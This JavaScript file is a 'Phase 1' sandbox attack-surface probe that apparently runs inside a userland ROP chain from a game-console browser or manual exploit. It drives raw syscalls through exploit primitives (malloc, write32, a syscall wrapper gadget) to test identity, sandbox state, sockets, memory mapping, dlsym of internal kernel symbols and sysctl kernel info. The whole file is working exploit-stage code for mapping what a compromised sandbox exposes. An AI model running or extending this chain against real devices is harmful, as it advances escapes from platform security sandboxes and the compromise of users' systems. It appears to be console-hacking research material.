// Sandbox attack-surface probe (Phase 1).
//
// Runs inside the existing userland ROP chain. Each entry is a syscall or
// native call; boot.js reports every return value as POC_RESULT and reads the
// registered output buffers as POC_OUT. The chain ends with errno(), so the
// fallback POC_ERRNO gives the errno of the last probe (sysctl).
//
// Post-pivot native_call() is not reliable in this exploit yet, so the probe
// stays in the single main chain. Keep batches small (<= 20 calls): the ROP
// chain lives in a fixed 0x1800 window. To probe a new batch, edit the calls
// below and reload the User's Guide.

globalThis.PROBE_OUTPUTS = [];

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function probe_syscall(tag, id, args) {
  const call = poc_syscall(id, args);
  call.tag = tag;
  return call;
}

function probe_call(tag, address, args) {
  const call = poc_call(address, args);
  call.tag = tag;
  return call;
}

function probe_output(tag, addr, length) {
  globalThis.PROBE_OUTPUTS.push({ tag: tag, addr: addr, length: length });
  return addr;
}

function probe_mib(values) {
  const addr = malloc(values.length * 4);
  for (let i = 0; i < values.length; i++) write32(addr + i * 4, values[i]);
  return addr;
}

function probe_size(value) {
  const addr = malloc(8);
  write64(addr, value);
  return addr;
}

function poc_run() {
  const calls = [];
  const sys = (tag, id, args) => {
    calls.push(probe_syscall(tag, id, args));
  };

  // Identity and sandbox state.
  sys('getuid', SYSCALL.getuid, []);
  sys('geteuid', SYSCALL.geteuid, []);
  sys('is_in_sandbox', SYSCALL.is_in_sandbox, []);

  // Thread and memory primitives.
  const tid = malloc(8);
  sys('thr_self', SYSCALL.thr_self, [tid]);
  probe_output('thr_self_tid', tid, 8);

  sys('mmap_anon', SYSCALL.mmap, [0, 0x1000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0]);

  // Socket and pipe primitives.
  sys('socket_inet', SYSCALL.socket, [AF_INET, SOCK_STREAM, 0]);

  const pair = malloc(8);
  sys('socketpair_unix', SYSCALL.socketpair, [AF_UNIX, SOCK_STREAM, 0, pair]);
  probe_output('socketpair_fds', pair, 8);

  const pipefds = malloc(8);
  sys('pipe', SYSCALL.pipe, [pipefds]);
  probe_output('pipe_fds', pipefds, 8);

  // Time.
  const timespec = malloc(0x10);
  sys('nanosleep_zero', SYSCALL.nanosleep, [timespec, 0]);

  // Path and filesystem visibility.
  const devnull = alloc_string('/dev/null');
  sys('open_dev_null', SYSCALL.open, [devnull, O_RDONLY]);

  const root = alloc_string('/');
  const statbuf = malloc(0x200);
  sys('stat_root', SYSCALL.stat, [root, statbuf]);
  probe_output('stat_root', statbuf, 0x80);

  // Loader-adjacent interfaces.
  const pathbuf = malloc(0x256);
  const pathlen = probe_size(0x256);
  sys('randomized_path', SYSCALL.randomized_path, [0, pathbuf, pathlen]);
  probe_output('randomized_path', pathbuf, 0x100);
  probe_output('randomized_path_len', pathlen, 8);

  const sym = alloc_string('sceKernelGetModuleListInternal');
  const dlsym_out = malloc(8);
  sys('dlsym_module_list', SYSCALL.dlsym, [LIBKERNEL_HANDLE, sym, dlsym_out]);
  probe_output('dlsym_out', dlsym_out, 8);

  // Kernel info via sysctl.
  const mib = probe_mib([1, 1]); // CTL_KERN / KERN_OSTYPE
  const sysctl_buf = malloc(0x100);
  const sysctl_len = probe_size(0x100);
  sys('sysctl_kern_ostype', SYSCALL.sysctl, [mib, 2, sysctl_buf, sysctl_len, 0, 0]);
  probe_output('sysctl_ostype', sysctl_buf, 0x40);
  probe_output('sysctl_len', sysctl_len, 8);

  // Capture the errno of the last syscall. Without a load gadget or a pipe,
  // this is the best per-run errno available.
  calls.push(probe_call('errno', native_context.targets.errno_fn, []));
  return calls;
}
